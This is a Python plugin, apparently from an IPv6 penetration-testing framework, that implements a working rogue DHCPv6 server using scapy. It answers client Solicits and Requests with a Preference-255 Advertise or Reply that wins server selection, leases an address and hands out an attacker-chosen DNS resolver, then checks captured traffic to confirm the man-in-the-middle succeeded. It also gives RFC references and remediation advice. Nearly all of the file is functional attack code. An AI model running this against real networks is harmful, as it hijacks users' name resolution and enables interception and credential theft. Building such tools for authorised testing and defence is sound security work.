"""Rogue DHCPv6 server (survey 2.4) - a reactive attack.

Root cause: DHCPv6 has no end-to-end client/server protection in practice; RFC 8415
Sec 22 calls the threat "inherently an insider threat". A client collects Advertise
messages for its first retransmission timeout and picks the best - EXCEPT that an
Advertise carrying Preference 255 makes it proceed immediately (RFC 8415 Sec 18.2.9).
So a rogue server that answers Solicits with Preference 255 wins selection and then
hands the client attacker-controlled configuration - above all a rogue DNS server
(man-in-the-middle).

Reactive: the engine sniffs client->server traffic; we answer each Solicit with an
Advertise and each Request/Renew with a Reply. ``synthetic_trigger`` lets a dry-run
preview the Advertise without listening.
"""
from __future__ import annotations

from scapy.layers.inet import UDP
from scapy.layers.inet6 import IPv6
from scapy.layers.l2 import Ether
from scapy.layers.dhcp6 import (
    DHCP6_Advertise,
    DHCP6_InfoRequest,
    DHCP6_Reply,
    DHCP6_Request,
    DHCP6_Solicit,
    DHCP6OptClientId,
    DHCP6OptDNSDomains,
    DHCP6OptDNSServers,
    DHCP6OptIAAddress,
    DHCP6OptIA_NA,
    DHCP6OptPref,
    DHCP6OptRapidCommit,
    DHCP6OptServerId,
    DUID_LL,
)

try:  # Renew is present in modern scapy; treat it like Request if available
    from scapy.layers.dhcp6 import DHCP6_Renew
except Exception:  # pragma: no cover
    DHCP6_Renew = None

from ptjanus6.core import wire
from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption

ALL_DHCP = "ff02::1:2"          # All_DHCP_Relay_Agents_and_Servers
SERVER_PORT = 547
CLIENT_PORT = 546


class RogueDHCPv6Server(AttackPlugin):
    id = "dhcpv6-rogue-server"
    name = "Rogue DHCPv6 server"
    category = "dhcpv6"
    aliases = ("rogue-server", "rogue-dhcp")
    description = (
        "Answer DHCPv6 Solicits with a Preference-255 Advertise (and Request/Renew with "
        "a Reply) handing out a rogue DNS server - wins selection and MITMs the client."
    )
    survey_ref = "2.4"
    rfc_refs = ("RFC 8415 Sec 22", "RFC 8415 Sec 18.2.9", "RFC 7610", "RFC 9915")
    severity = "high"
    reactive = True
    dangerous = True
    requires_root = True
    efficacy = (
        "High where DHCPv6-Shield (RFC 7610) is absent and the client solicits, honours "
        "Preference 255, and actually queries the advertised DNS during the window."
    )

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("dns", "rogue recursive DNS server(s) to advertise, comma-separated",
                         default="2001:db8:dead::53"),
            PluginOption("domain-search", "DNS search domain(s), comma-separated (opt 24)",
                         default=None),
            PluginOption("offer", "IPv6 address to lease to the client",
                         default="2001:db8:dead::1000"),
            PluginOption("lease", "also hand out an IA_NA address lease (default True)",
                         default=True, type=bool),
            PluginOption("valid-lifetime", "leased address valid lifetime in seconds",
                         default=600, type=int),
            PluginOption("preference", "DHCPv6 server preference (255 wins immediately)",
                         default=255, type=int),
        ]

    def sniff_filter(self, ctx: AttackContext) -> str:
        # Client -> server messages (Solicit / Request / Renew / InfoRequest) arrive on UDP 547.
        return f"udp and dst port {SERVER_PORT}"

    # -------------------------------------------------- reactive reply construction
    def _reply_for(self, ctx: AttackContext, trigger):
        is_solicit = trigger.haslayer(DHCP6_Solicit)
        is_inforeq = trigger.haslayer(DHCP6_InfoRequest)
        is_reqlike = trigger.haslayer(DHCP6_Request) or (
            DHCP6_Renew is not None and trigger.haslayer(DHCP6_Renew)
        )
        if not (is_solicit or is_inforeq or is_reqlike):
            return None

        msg = (
            trigger.getlayer(DHCP6_Solicit)
            or trigger.getlayer(DHCP6_Request)
            or trigger.getlayer(DHCP6_InfoRequest)
        )
        if msg is None and DHCP6_Renew is not None:
            msg = trigger.getlayer(DHCP6_Renew)
        trid = getattr(msg, "trid", 0) if msg is not None else 0

        client_ip = trigger[IPv6].src if trigger.haslayer(IPv6) else "fe80::2"
        client_mac = trigger[Ether].src if trigger.haslayer(Ether) else "02:00:00:00:00:02"
        client_duid = trigger[DHCP6OptClientId].duid if trigger.haslayer(DHCP6OptClientId) else None
        iaid = trigger[DHCP6OptIA_NA].iaid if trigger.haslayer(DHCP6OptIA_NA) else 0
        rapid = is_solicit and trigger.haslayer(DHCP6OptRapidCommit)

        reply_cls = DHCP6_Advertise if (is_solicit and not rapid) else DHCP6_Reply
        payload = reply_cls(trid=trid)
        payload /= DHCP6OptServerId(duid=DUID_LL(lladdr=ctx.src_mac))
        if client_duid is not None:
            payload /= DHCP6OptClientId(duid=client_duid)
        if rapid:
            payload /= DHCP6OptRapidCommit()
        if bool(ctx.opt("lease", True)) and not is_inforeq:
            valid = max(1, int(ctx.opt("valid-lifetime", 600)))
            pref = min(valid, max(1, (valid * 5) // 8))
            payload /= DHCP6OptIA_NA(
                iaid=iaid, T1=max(1, valid // 3), T2=max(1, valid // 2),
                ianaopts=[DHCP6OptIAAddress(addr=ctx.opt("offer", "2001:db8:dead::1000"),
                                            preflft=pref, validlft=valid)],
            )
        payload /= DHCP6OptPref(prefval=int(ctx.opt("preference", 255)))
        raw_dns = str(ctx.opt("dns", "2001:db8:dead::53"))
        dns_list = [d.strip() for d in raw_dns.split(",") if d.strip()]
        if dns_list:
            payload /= DHCP6OptDNSServers(dnsservers=dns_list)
        search = ctx.opt("domain-search")
        if search:
            domains = [d.strip() for d in str(search).split(",") if d.strip()]
            if domains:
                payload /= DHCP6OptDNSDomains(dnsdomains=domains)

        eth = Ether(src=ctx.src_mac, dst=client_mac)
        return (eth / IPv6(src=ctx.src_ip, dst=client_ip)
                / UDP(sport=SERVER_PORT, dport=CLIENT_PORT) / payload)

    def respond(self, ctx: AttackContext, trigger) -> list:
        if trigger is None:
            return []
        reply = self._reply_for(ctx, trigger)
        return [reply] if reply is not None else []

    def synthetic_trigger(self, ctx: AttackContext):
        """A representative client Solicit so dry-run can preview the Advertise."""
        return (Ether(src="02:00:00:00:00:bb", dst=wire.ipv6_multicast_mac(ALL_DHCP))
                / IPv6(src="fe80::bb", dst=ALL_DHCP, hlim=1)
                / UDP(sport=CLIENT_PORT, dport=SERVER_PORT)
                / DHCP6_Solicit(trid=0x112233)
                / DHCP6OptClientId(duid=DUID_LL(lladdr="02:00:00:00:00:bb"))
                / DHCP6OptIA_NA(iaid=0xAABBCCDD))

    # -------------------------------------------------- attacker-observable verification
    def verify_filter(self, ctx: AttackContext) -> str | None:
        return "ip6 and udp dst port 53"

    def verify(self, ctx: AttackContext, observed: list) -> list[dict]:
        from scapy.layers.inet import UDP
        from scapy.layers.inet6 import IPv6

        srcs: set[str] = set()
        count = 0
        sample = None
        for pkt in observed:
            try:
                if pkt.haslayer(IPv6) and pkt.haslayer(UDP) and int(pkt[UDP].dport) == 53:
                    count += 1
                    srcs.add(pkt[IPv6].src)
                    if sample is None:
                        sample = (pkt[IPv6].src, pkt[IPv6].dst)
            except Exception:
                continue
        if not count:
            return []
        ev = f"{sample[0]} -> {sample[1]}" if sample else "n/a"
        return [{
            "type": "dhcpv6-dns-mitm",
            "title": "Client used the attacker's rogue DNS resolver",
            "severity": "high", "vantage": "observable",
            "rfc": "RFC 8415 Sec 22; RFC 8415 Sec 18.2.9",
            "detail": (
                f"{len(srcs)} client(s) ({', '.join(sorted(srcs))}) sent DNS queries to the "
                "attacker-advertised resolver after the Preference-255 Advertise won "
                "selection - the attacker now MITMs the client's name resolution."
            ),
            "evidence": f"{count} DNS query packet(s); e.g. {ev}",
            "remediation": self.remediation(),
        }]

    def remediation(self) -> str:
        return (
            "Deploy DHCPv6-Shield (RFC 7610 / BCP 199): drop server-sourced messages "
            "except on trusted switch ports, parsing the full header chain. Combine with "
            "SAVI-DHCP (RFC 7513) DHCP-Trust ports. RFC 9915 (STD 102, obsoleting RFC 8415) "
            "retains the same insider-threat security model."
        )
